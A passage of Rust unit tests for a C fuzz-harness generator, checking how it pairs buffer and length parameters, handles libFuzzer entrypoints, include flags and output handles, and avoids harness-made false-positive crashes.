                c_type: "const char *".to_owned(),
            }],
            return_type: "int".to_owned(),
            target_includes: vec!["target.h".to_owned()],
            target_includes_dirs: vec![PathBuf::from("/proj/inc")],
            target_sources: vec![PathBuf::from("/tmp/source.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: false,
            c_runtime_include: PathBuf::from("/rt"),
            type_defs: Vec::new(),
            result_cleanup: None,
        };

        let result = generate_c_direct_harness(args).unwrap();
        let mk = fs::read_to_string(&result.makefile).unwrap();
        assert!(
            mk.contains("-iquote /proj/inc"),
            "project include dirs must be passed as -iquote: {mk}"
        );
        assert!(
            mk.contains("-idirafter /proj/inc"),
            "project include dirs must ALSO be -idirafter so angled self-includes resolve: {mk}"
        );
        assert!(
            !mk.contains("-I /proj/inc"),
            "project include dirs must NOT be passed as -I (would shadow system headers): {mk}"
        );
        assert!(
            !mk.contains("-isystem /proj/inc"),
            "-isystem does not prevent system-header shadowing; must be -iquote: {mk}"
        );
        assert!(mk.contains("-I ."), "harness cwd must stay -I .: {mk}");
        assert!(
            mk.contains("-I /rt"),
            "the bhf c_runtime include must stay -I: {mk}"
        );
    }

    #[test]
    fn generate_c_direct_harness_handles_void_return() {
        let (_out_guard, out) = temp_dir("emit-void");
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: "H-C002".to_owned(),
            output_dir: out.clone(),
            source_path: PathBuf::from("/tmp/x.c"),
            target: cfunction("noop"),
            params: vec![],
            return_type: "void".to_owned(),
            target_includes: Vec::new(),
            target_includes_dirs: Vec::new(),
            target_sources: vec![PathBuf::from("/tmp/x.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: false,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: Vec::new(),
            result_cleanup: None,
        };

        let result = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();
        assert!(
            !main.contains("R = noop"),
            "void return should not bind R, got:\n{main}"
        );
        assert!(main.contains("noop();"));
    }

    #[test]
    fn existing_libfuzzer_entrypoint_is_not_wrapped_recursively() {
        let (_out_guard, out) = temp_dir("c-existing-libfuzzer");
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: "H-C003".to_owned(),
            output_dir: out,
            source_path: PathBuf::from("/tmp/fuzz.c"),
            target: cfunction("LLVMFuzzerTestOneInput"),
            params: vec![
                CParameter {
                    name: "data".to_owned(),
                    c_type: "const uint8_t *".to_owned(),
                },
                CParameter {
                    name: "size".to_owned(),
                    c_type: "size_t".to_owned(),
                },
            ],
            return_type: "int".to_owned(),
            target_includes: Vec::new(),
            target_includes_dirs: Vec::new(),
            target_sources: vec![PathBuf::from("/tmp/fuzz.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: false,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: Vec::new(),
            result_cleanup: None,
        };

        let result = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();
        let makefile = fs::read_to_string(&result.makefile).unwrap();

        // The project supplies LLVMFuzzerTestOneInput; the harness only DECLARES
        // it (extern) and never defines a body, so it can't be redefined or call
        // itself recursively.
        assert!(
            main.contains("extern int LLVMFuzzerTestOneInput(const uint8_t *Data, size_t Size);"),
            "passthrough harness must declare the project entrypoint extern: {main}"
        );
        assert!(
            !main.contains("int LLVMFuzzerTestOneInput(const uint8_t *Data, size_t Size) {"),
            "existing libFuzzer target must not be redefined with a body: {main}"
        );
        // Instead of mixing libFuzzer's own main (the #388 driver-glue crash), the
        // harness provides a lightweight bhf driver `main` with a per-spawn and
        // a persistent framed mode, plus a SanitizerCoverage edge-coverage runtime.
        assert!(
            main.contains("int main(int argc, char **argv)"),
            "passthrough harness must provide a bhf driver main: {main}"
        );
        assert!(
            main.contains("BHF_FRAMED") && main.contains("__sanitizer_cov_trace_pc_guard"),
            "driver must carry the framed protocol + coverage runtime: {main}"
        );
        assert!(
            main.find("#undef getenv") < main.find("getenv(\"BHF_COV_SHM\")"),
            "target-header getenv redirects must be cleared before the coverage runtime: {main}"
        );
        // The DEFAULT driver build must NOT link libFuzzer's own main (it ships its
        // own driver); libFuzzer is a separate opt-in target for external drivers.
        let cflags_line = makefile
            .lines()
            .find(|l| l.trim_start().starts_with("BHF_CFLAGS ?="))
            .expect("the default build's BHF_CFLAGS line");
        assert!(
            !cflags_line.contains("fuzzer"),
            "default CFLAGS must not enable libFuzzer: {makefile}"
        );
        assert!(
            makefile.contains("libfuzzer: main_libfuzzer")
                && makefile.contains("-fsanitize=fuzzer,address,undefined"),
            "a dedicated opt-in libFuzzer target must exist: {makefile}"
        );
        crate::compiler_family::assert_default_clang_coverage(&makefile, "BHF_CFLAGS ?=");
        assert!(
            makefile.contains("main.c /tmp/fuzz.c"),
            "project fuzz source should still be linked: {makefile}"
        );
    }

    #[test]
    fn buffer_length_pair_emits_coherent_data_size_decoder() {
        let (_out_guard, out) = temp_dir("emit-pair");
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: "H-C004".to_owned(),
            output_dir: out.clone(),
            source_path: PathBuf::from("/tmp/parser.c"),
            target: cfunction("cJSON_ParseWithLength"),
            params: vec![
                CParameter {
                    name: "value".to_owned(),
                    c_type: "const char *".to_owned(),
                },
                CParameter {
                    name: "buffer_length".to_owned(),
                    c_type: "size_t".to_owned(),
                },
            ],
            return_type: "int".to_owned(),
            target_includes: Vec::new(),
            target_includes_dirs: Vec::new(),
            target_sources: vec![PathBuf::from("/tmp/parser.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: false,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: Vec::new(),
            result_cleanup: None,
        };

        let result = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();

        assert!(
            main.contains("const char * value = (const char *)Data"),
            "expected pair buffer decoder, got:\n{main}",
        );
        assert!(
            main.contains("size_t buffer_length = (size_t)Size"),
            "expected pair length decoder, got:\n{main}",
        );
        assert!(
            !main.contains("bhf_c_string(&Cur, 4096)"),
            "pair-detected buffer should NOT use bhf_c_string",
        );
        assert!(
            !main.contains("bhf_bounded_length(&Cur"),
            "pair-detected length should mirror Size, not be bounded-decoded",
        );
        assert!(
            !main.contains("free(value)"),
            "pair-detected buffer borrows Data; no free()",
        );
    }

    #[test]
    fn begin_end_pointer_pair_brackets_one_span() {
        // libexpat's `matchkey(const char *start, const char *end, const char *key)`
        // walks `for (; start != end; start++)`. Two independent allocations make
        // that walk leave one heap block toward an unrelated address, which ASan
        // reports as a heap-buffer-overflow in correct library code.
        let (_out_guard, out) = temp_dir("emit-begin-end");
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: "H-C005".to_owned(),
            output_dir: out.clone(),
            source_path: PathBuf::from("/tmp/xmlmime.c"),
            target: cfunction("matchkey"),
            params: vec![
                CParameter {
                    name: "start".to_owned(),
                    c_type: "const char *".to_owned(),
                },
                CParameter {
                    name: "end".to_owned(),
                    c_type: "const char *".to_owned(),
                },
                CParameter {
                    name: "key".to_owned(),
                    c_type: "const char *".to_owned(),
                },
            ],
            return_type: "int".to_owned(),
            target_includes: Vec::new(),
            target_includes_dirs: Vec::new(),
            target_sources: vec![PathBuf::from("/tmp/xmlmime.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: false,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: Vec::new(),
            result_cleanup: None,
        };

        let main = fs::read_to_string(&generate_c_direct_harness(args).unwrap().main_c).unwrap();
        // The bracketed span is the input the cursor left after `key`.
        assert!(
            main.contains("const char * start = (const char *)_bhf_rest_p"),
            "the begin pointer must borrow the span, got:\n{main}"
        );
        assert!(
            main.contains("const char * end = (const char *)_bhf_rest_p + _bhf_rest_size_p"),
            "the end pointer must be the SAME span's end, got:\n{main}"
        );
        assert!(
            !main.contains("free(start)") && !main.contains("free(end)"),
            "a bracketing pair borrows Data; no free()"
        );
        // The unrelated third string is still decoded independently.
        assert!(
            main.contains("key = bhf_c_string(&Cur"),
            "an unpaired string must keep its own decoder, got:\n{main}"
        );
    }

    /// A `[begin, end)` pair in a call with another buffer takes a slice of
    /// its own, and `end` points one past the slice's copy: the argument
    /// trace shows it as an empty span end instead of reading past the copy,
    /// and the static decode gives what the trace prints.
    #[test]
    fn built_c_harness_traces_the_end_of_a_sliced_begin_end_pair() {
        let Some((_out_guard, out)) = build_c_harness(
            "match_span",
            &[
                ("begin", "const char *"),
                ("end", "const char *"),
                ("key", "const uint8_t *"),
                ("keylen", "size_t"),
            ],
            "#include <stdint.h>\n#include <stddef.h>\n\
             int match_span(const char *begin, const char *end, const uint8_t *key, size_t keylen) {\n\
             \x20   return begin != end && keylen ? begin[0] == (char)key[0] : 0;\n\
             }\n",
        ) else {
            return;
        };
        let input = [3, 0, 0, 0, b'a', b'b', b'c', b'd', b'e', b'f', b'g', b'h'];
        let args = traced_args(&out, &input, Some("1"));
        let begin = traced(&args, "begin", None);
        assert_eq!(begin["span"], serde_json::json!([4, 7]), "{args:#?}");
        assert_eq!(begin["preview_hex"], "616263");
        let end = traced(&args, "end", None);
        assert_eq!(end["len"], 0, "{end}");
        let key = traced(&args, "key", None);
        assert_eq!(key["span"], serde_json::json!([7, 12]));
        assert_eq!(key["preview_hex"], "6465666768");
        assert_eq!(traced(&args, "keylen", None)["value"], "5");
        let layout = crate::arg_layout::ArgLayout::read(&out).unwrap().unwrap();
        let decoder = |name: &str| {
            layout
                .params()
                .find(|param| param.name == name)
                .map(|param| param.decoder.clone())
        };
        assert_eq!(decoder("end").as_deref(), Some("input_end"));
        assert_eq!(decoder("begin").as_deref(), Some("input_buffer"));
        for input in [&input[..], b"", &[0x41; 9], &[0, 0, 0, 0, b'k']] {
            assert_layout_matches_trace(&out, input);
        }
        fs::remove_dir_all(&out).ok();
    }

    #[test]
    fn cstring_with_int_out_param_nul_terminates_and_does_not_mispair() {
        // te_interp(const char *expression, int *error): `error` is an OUT-PARAM
        // error flag, NOT a length. It must NOT pair with the buffer (which bound
        // `*error = Size` and passed the C-string as the raw, non-NUL-terminated
        // `Data` span, so the parser read past the end — a systematic ASan
        // heap-buffer-overflow FALSE POSITIVE). Instead the string must use the
        // NUL-terminating `bhf_c_string` decoder and `error` an out-param scratch.
        let (_out_guard, out) = temp_dir("emit-cstring-outparam");
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: "H-C009".to_owned(),
            output_dir: out.clone(),
            source_path: PathBuf::from("/tmp/tinyexpr.c"),
            target: cfunction("te_interp"),
            params: vec![
                CParameter {
                    name: "expression".to_owned(),
                    c_type: "const char *".to_owned(),
                },
                CParameter {
                    name: "error".to_owned(),
                    c_type: "int *".to_owned(),
                },
            ],
            return_type: "double".to_owned(),
            target_includes: vec!["tinyexpr.h".to_owned()],
            target_includes_dirs: vec![PathBuf::from("/tmp")],
            target_sources: vec![PathBuf::from("/tmp/tinyexpr.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: false,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: Vec::new(),
            result_cleanup: None,
        };

        let result = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();
        // The C-string must be NUL-terminated, not a raw Data cast.
        assert!(
            main.contains("bhf_c_string(&Cur"),
            "lone const char* C-string must use the NUL-terminating decoder:\n{main}"
        );
        assert!(
            !main.contains("const char * expression = (const char *)Data"),
            "C-string must NOT be passed as the non-NUL-terminated raw Data span:\n{main}"
        );
        // `error` must be an out-param scratch, NOT bound to Size as a length
        // (the mis-pair emitted `int _bhf_in_error = (int)Size`).
        assert!(
            !main.contains("_bhf_in_error = (int)Size"),
            "int* error must not be mis-bound as a length:\n{main}"
        );
        assert!(
            main.contains("te_interp(expression, error)"),
            "call must still pass both args:\n{main}"
        );
    }

    #[test]
    fn raw_buffer_with_non_count_int_does_not_mispair() {
        // log_log(int level, const char *file, int line, const char *fmt): `file`
        // is a filename and `line` a line number — NOT a (buffer, length) pair.
        // Mis-pairing bound `file` to the raw non-NUL Data span and `line` to
        // Size, so a %s-print of `file` ran off the end (heap-buffer-overflow
        // FALSE POSITIVE). Neither name is buffer- nor length-shaped, so both
        // must use the standalone NUL-terminating string + scalar decoders.
        let (_out_guard, out) = temp_dir("emit-file-line-nopair");
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: "H-C00L".to_owned(),
            output_dir: out.clone(),
            source_path: PathBuf::from("/tmp/log.c"),
            target: cfunction("log_log"),
            params: vec![
                CParameter {
                    name: "level".to_owned(),
                    c_type: "int".to_owned(),
                },
                CParameter {
                    name: "file".to_owned(),
                    c_type: "const char *".to_owned(),
                },
                CParameter {
                    name: "line".to_owned(),
                    c_type: "int".to_owned(),
                },
                CParameter {
                    name: "fmt".to_owned(),
                    c_type: "const char *".to_owned(),
                },
            ],
            return_type: "void".to_owned(),
            target_includes: vec!["log.h".to_owned()],
            target_includes_dirs: vec![PathBuf::from("/tmp")],
            target_sources: vec![PathBuf::from("/tmp/log.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: false,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: Vec::new(),
            result_cleanup: None,
        };
        let result = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();
        assert!(
            main.contains("char *file = bhf_c_string(&Cur"),
            "file must be a NUL-terminated string, not the raw Data span:\n{main}"
        );
        assert!(
            main.contains("int line = bhf_i32(&Cur)"),
            "line must be a plain scalar, not Size:\n{main}"
        );
        assert!(
            !main.contains("file = (const char *)Data"),
            "file must not be the raw non-NUL-terminated Data span:\n{main}"
        );
        assert!(
            !main.contains("line = (int)Size"),
            "line must not be mis-bound to Size as a length:\n{main}"
        );
    }

    #[test]
    fn raw_buffer_with_count_named_int_still_pairs() {
        // norm_basic_str(const char *src, int srclen): `src` is buffer-shaped and
        // `srclen` count-shaped, a genuine (buffer, length) pair — it must STILL
        // bind to (Data, Size) so the callee reads exactly the input span (the
        // name-gate must not over-correct and break real pairs).
        let (_out_guard, out) = temp_dir("emit-src-srclen-pair");
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: "H-C00P".to_owned(),
            output_dir: out.clone(),
            source_path: PathBuf::from("/tmp/toml.c"),
            target: cfunction("norm_basic_str"),
            params: vec![
                CParameter {
                    name: "src".to_owned(),
                    c_type: "const char *".to_owned(),
                },
                CParameter {
                    name: "srclen".to_owned(),
                    c_type: "int".to_owned(),
                },
            ],
            return_type: "void".to_owned(),
            target_includes: vec!["toml.h".to_owned()],
            target_includes_dirs: vec![PathBuf::from("/tmp")],
            target_sources: vec![PathBuf::from("/tmp/toml.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: false,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: Vec::new(),
            result_cleanup: None,
        };
        let result = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();
        assert!(
            main.contains("src = (const char *)Data"),
            "src must bind to the raw Data span as the paired buffer:\n{main}"
        );
        assert!(
            main.contains("srclen = (int)Size"),
            "srclen must bind to Size as the paired length:\n{main}"
        );
    }

    #[test]
    fn east_const_buffer_length_pair_is_coalesced_not_independently_fuzzed() {
        // id3tag shape: `id3tag_load(void const* data, size_t size, ...)`. East-const
        // (`void const*`) must pair like West-const so `size` mirrors `Size`. Without
        // this, `size` was an INDEPENDENT bhf_bounded_length and the callee read far
        // past the real buffer — a spurious OOB (id3tag read 16k from a 23-byte input).
        let (_out_guard, out) = temp_dir("emit-east-const");
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: "H-C00E".to_owned(),
            output_dir: out,
            source_path: PathBuf::from("/tmp/id3.c"),
            target: cfunction("id3tag_load"),
            params: vec![
                CParameter {
                    name: "data".to_owned(),
                    c_type: "void const *".to_owned(),
                },
                CParameter {
                    name: "size".to_owned(),
                    c_type: "size_t".to_owned(),
                },
            ],
            return_type: "int".to_owned(),
            target_includes: Vec::new(),
            target_includes_dirs: Vec::new(),
            target_sources: vec![PathBuf::from("/tmp/id3.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: false,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: Vec::new(),
            result_cleanup: None,
        };
        let result = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();
        assert!(
            main.contains("size = (size_t)Size"),
            "East-const size must mirror Size (paired), got:\n{main}",
        );
        assert!(
            !main.contains("bhf_bounded_length(&Cur"),
            "East-const length must NOT be independently fuzzed, got:\n{main}",
        );
    }

    #[test]
    fn const_input_buffer_with_length_pointer_binds_length_to_size() {
        // mz_uncompress2 shape: `(const unsigned char *pSource, mz_ulong *pSource_len)`
        // where `*pSource_len` is the source length the callee reads. It must be
        // bound to the actual buffer size; an independent fuzzed `*pSource_len`
        // larger than the buffer drove a spurious heap-buffer-overflow in miniz's
        // tinfl_decompress (the harness lied about the source length).
        let (_out_guard, out) = temp_dir("emit-inbuf-lenptr");
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: "H-C0FF".to_owned(),
            output_dir: out,
            source_path: PathBuf::from("/tmp/dec.c"),
            target: cfunction("decompress"),
            params: vec![
                CParameter {
                    name: "pSource".to_owned(),
                    c_type: "const unsigned char *".to_owned(),
                },
                CParameter {
                    name: "pSource_len".to_owned(),
                    c_type: "mz_ulong *".to_owned(),
                },
            ],
            return_type: "int".to_owned(),
            target_includes: Vec::new(),
            target_includes_dirs: Vec::new(),
            target_sources: vec![PathBuf::from("/tmp/dec.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: false,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: Vec::new(),
            result_cleanup: None,
        };
        let result = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();
        assert!(
            main.contains("pSource = (const unsigned char *)Data"),
            "input buffer must borrow Data, got:\n{main}",
        );
        assert!(
            main.contains("(mz_ulong)Size") && main.contains("*pSource_len = &_bhf_in_pSource_len"),
            "length pointer must bind *pSource_len to the buffer size (Size), got:\n{main}",
        );
        assert!(
            !main.contains("bhf_bounded_length(&Cur"),
            "length must NOT be independently fuzzed (would read past the buffer), got:\n{main}",
        );
    }

    #[test]
    fn streaming_byte_cursors_are_coupled_to_their_in_out_counts() {
        // BrotliDecoderDecompressStream shape. Both count/cursor pairs must share
        // real storage boundaries; independent scalar and pointer decoders would
        // manufacture an overread or overwrite in the harness itself.
        let (_out_guard, out) = temp_dir("emit-stream-cursors");
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: "H-CSTREAM".to_owned(),
            output_dir: out,
            source_path: PathBuf::from("/tmp/dec.c"),
            target: cfunction("stream_decode"),
            params: vec![
                CParameter {
                    name: "available_in".to_owned(),
                    c_type: "size_t *".to_owned(),
                },
                CParameter {
                    name: "next_in".to_owned(),
                    c_type: "const uint8_t **".to_owned(),
                },
                CParameter {
                    name: "available_out".to_owned(),
                    c_type: "size_t *".to_owned(),
                },
                CParameter {
                    name: "next_out".to_owned(),
                    c_type: "uint8_t **".to_owned(),
                },
            ],
            return_type: "int".to_owned(),
            target_includes: Vec::new(),
            target_includes_dirs: Vec::new(),
            target_sources: vec![PathBuf::from("/tmp/dec.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: false,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: Vec::new(),
            result_cleanup: None,
        };
        let result = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();
        assert!(
            main.contains("_bhf_stream_available_in = (size_t)Size"),
            "{main}"
        );
        assert!(
            main.contains("const uint8_t * _bhf_stream_next_in = (const uint8_t *)Data"),
            "{main}"
        );
        assert!(
            main.contains(
                "_bhf_stream_available_out = (size_t)(_bhf_buf_next_out ? _bhf_cap_next_out : 0)"
            ),
            "{main}"
        );
        assert!(
            main.contains("uint8_t * _bhf_buf_next_out = (uint8_t *)malloc"),
            "{main}"
        );
        assert!(
            main.contains("uint8_t * * next_out = &_bhf_stream_next_out"),
            "{main}"
        );
        assert!(main.contains("free(_bhf_buf_next_out)"), "{main}");
    }

    #[test]
    fn typed_output_array_with_typedef_count_is_sized_not_independently_fuzzed() {
        // cgltf shape: `read_floats(cgltf_float *out, cgltf_size element_size)` writes
        // `element_size` floats into `out`. `cgltf_size` is a project typedef for
        // size_t the NAME-based length check misses, so the pair went undetected:
        // `out` was a single stack float while `element_size` was fuzzed huge -> a
        // spurious stack-buffer-overflow. The registry-aware count check must pair
        // them so `out` is calloc'd to `element_size` elements.
        let (_work_guard, work) = temp_dir("emit-typed-array-typedef-count");
        let header_source = r#"
            #include <stddef.h>
            typedef float cgltf_float;
            typedef size_t cgltf_size;
            int read_floats(cgltf_float *out, cgltf_size element_size);
        "#;
        let defs = c_parser::parse_c_type_defs(header_source).unwrap();
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: "H-CTYPED".to_owned(),
            output_dir: work.join("harness"),
            source_path: PathBuf::from("/tmp/rd.c"),
            target: cfunction("read_floats"),
            params: vec![
                CParameter {
                    name: "out".to_owned(),
                    c_type: "cgltf_float *".to_owned(),
                },
                CParameter {
                    name: "element_size".to_owned(),
                    c_type: "cgltf_size".to_owned(),
                },
            ],
            return_type: "int".to_owned(),
            target_includes: Vec::new(),
            target_includes_dirs: Vec::new(),
            target_sources: vec![PathBuf::from("/tmp/rd.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: false,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: vec![defs],
            result_cleanup: None,
        };
        let result = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();
        assert!(
            main.contains("calloc(_bhf_n_out"),
            "output array must be sized to the count (calloc'd), got:\n{main}",
        );
        assert!(
            main.contains("element_size = (cgltf_size)(out ? _bhf_n_out : 0)"),
            "count must equal the array's element count, got:\n{main}",
        );
        assert!(
            !main.contains("bhf_bounded_length(&Cur, 0, 0x7fffffff)"),
            "typedef count must be paired, not fuzzed to INT_MAX, got:\n{main}",
        );
    }

    #[test]
    fn double_pointer_output_handle_in_parser_gets_null_scratch() {
        // cgltf_parse shape: `parse(const opts *o, const void *data, cgltf_size size,
        // result **out)`. The `result **` output handle (callee allocates and stores
        // at *out) must get a NULL scratch passed by address so the canonical
        // parse(data, size, T **out) entry harnesses at all — previously the `T **`
        // was rejected as not-drivable and the whole parser was skipped. `cgltf_size`
        // (a size_t typedef) must also be recognized so (data, size) pairs.
        let (_work_guard, work) = temp_dir("emit-dptr-handle");
        let header_source = r#"
            #include <stddef.h>
            typedef size_t cgltf_size;
            typedef struct opts { int flags; } opts;
            typedef struct result { int n; } result;
            int parse(const opts *o, const void *data, cgltf_size size, result **out);
        "#;
        let defs = c_parser::parse_c_type_defs(header_source).unwrap();
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: "H-CDPTR".to_owned(),
            output_dir: work.join("harness"),
            source_path: PathBuf::from("/tmp/p.c"),
            target: cfunction("parse"),
            params: vec![
                CParameter {
                    name: "o".to_owned(),
                    c_type: "const opts *".to_owned(),
                },
                CParameter {
                    name: "data".to_owned(),
                    c_type: "const void *".to_owned(),
                },
                CParameter {
                    name: "size".to_owned(),
                    c_type: "cgltf_size".to_owned(),
                },
                CParameter {
                    name: "out".to_owned(),
                    c_type: "result **".to_owned(),
                },
            ],
            return_type: "int".to_owned(),
            target_includes: Vec::new(),
            target_includes_dirs: Vec::new(),
            target_sources: vec![PathBuf::from("/tmp/p.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: false,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: vec![defs],
            result_cleanup: None,
        };
        let result_h = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result_h.main_c).unwrap();
        assert!(
            main.contains("data = (const void *)Data"),
            "data must borrow Data, got:\n{main}",
        );
        assert!(
            main.contains("size = (cgltf_size)Size"),
            "cgltf_size must pair to the actual length (Size), got:\n{main}",
        );
        assert!(
            main.contains("result * _bhf_out_out = 0") && main.contains(", &_bhf_out_out)"),
            "T** output handle must be a NULL scratch passed by address, got:\n{main}",
        );
    }

    #[test]
    fn parser_config_struct_is_zeroed_not_fuzzed() {
        // cgltf_parse shape: `parse(const cgltf_options *o, const void *data,
        // cgltf_size size)`. The options struct carries a `json_token_count` size
        // field that cgltf trusts as an allocation count; fabricating it from fuzz
        // bytes made cgltf allocate ~55 GB (CWE-789) before parsing a byte — a
        // harness artifact, not a target bug. Beside a (data, size) buffer the
        // config struct must be a zeroed default (library behaviour), NOT fuzzed.
        let (_work_guard, work) = temp_dir("emit-cfg-zero");
        let header_source = r#"
            #include <stddef.h>
            typedef size_t cgltf_size;
            typedef struct cgltf_options {
                int type;
                cgltf_size json_token_count;
            } cgltf_options;
            int parse(const cgltf_options *o, const void *data, cgltf_size size);
        "#;
        let defs = c_parser::parse_c_type_defs(header_source).unwrap();
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: "H-CCFG".to_owned(),
            output_dir: work.join("harness"),
            source_path: PathBuf::from("/tmp/p.c"),
            target: cfunction("parse"),
            params: vec![
                CParameter {
                    name: "o".to_owned(),
                    c_type: "const cgltf_options *".to_owned(),
                },
                CParameter {
                    name: "data".to_owned(),
                    c_type: "const void *".to_owned(),
                },
                CParameter {
                    name: "size".to_owned(),
                    c_type: "cgltf_size".to_owned(),
                },
            ],
            return_type: "int".to_owned(),
            target_includes: Vec::new(),
            target_includes_dirs: Vec::new(),
            target_sources: vec![PathBuf::from("/tmp/p.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: false,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: vec![defs],
            result_cleanup: None,
        };
        let result_h = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result_h.main_c).unwrap();
        assert!(
            main.contains("cgltf_options _bhf_cfg_o; memset(&_bhf_cfg_o, 0, sizeof _bhf_cfg_o)"),
            "config struct must be a zeroed library default, got:\n{main}",
        );
        assert!(
            !main.contains("bhf_bounded_length"),
            "config size field (json_token_count) must NOT be fuzzed, got:\n{main}",
        );
        assert!(
            main.contains("size = (cgltf_size)Size"),
            "the real (data, size) pair must still coalesce, got:\n{main}",
        );
    }

    #[test]
    fn out_handle_with_known_deallocator_is_freed_to_avoid_leak_on_valid_input() {
        // cgltf_parse shape with a known deallocator: the callee heap-allocates a
        // `result` and stores its pointer at `*out`. A delete-only lifecycle entry
        // (the CLI discovers `result_free` from the headers) means the harness must
        // free the handle after the call — otherwise every valid input that parses
        // successfully leaks the result, a CWE-401 false positive on the canonical
        // parser shape.
        let (_work_guard, work) = temp_dir("emit-out-handle-free");
        let header_source = r#"
            #include <stddef.h>
            typedef size_t cgltf_size;
            typedef struct result { int n; } result;
            int parse(const void *data, cgltf_size size, result **out);
            void result_free(result *r);
        "#;
        let defs = c_parser::parse_c_type_defs(header_source).unwrap();
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: vec![CHandleLifecycle {
                handle_type: "result".to_owned(),
                init: None,
                delete: Some("result_free".to_owned()),
                init_returns_handle: false,
                init_args: vec![],
            }],
            drive_plan: None,
            harness_id: "H-COHF".to_owned(),
            output_dir: work.join("harness"),
            source_path: PathBuf::from("/tmp/p.c"),
            target: cfunction("parse"),
            params: vec![
                CParameter {
                    name: "data".to_owned(),
                    c_type: "const void *".to_owned(),
                },
                CParameter {
                    name: "size".to_owned(),
                    c_type: "cgltf_size".to_owned(),
                },
                CParameter {
                    name: "out".to_owned(),
                    c_type: "result **".to_owned(),
                },
            ],
            return_type: "int".to_owned(),
            target_includes: Vec::new(),
            target_includes_dirs: Vec::new(),
            target_sources: vec![PathBuf::from("/tmp/p.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: false,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: vec![defs],
            result_cleanup: None,
        };
        let result_h = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result_h.main_c).unwrap();
        assert!(
            main.contains("result * _bhf_out_out = 0") && main.contains(", &_bhf_out_out)"),
            "out-handle NULL scratch must still be emitted, got:\n{main}",
        );
        assert!(
            main.contains("if (_bhf_out_out) result_free(_bhf_out_out)"),
            "out-handle must be freed via the known deallocator, got:\n{main}",
        );
    }

    #[test]
    fn typed_array_count_pair_sizes_array_to_count_not_a_fabricated_singleton() {
        // jsmn_parse shape: `(<elem> *tokens, size_t num_tokens)`. Synthesising the
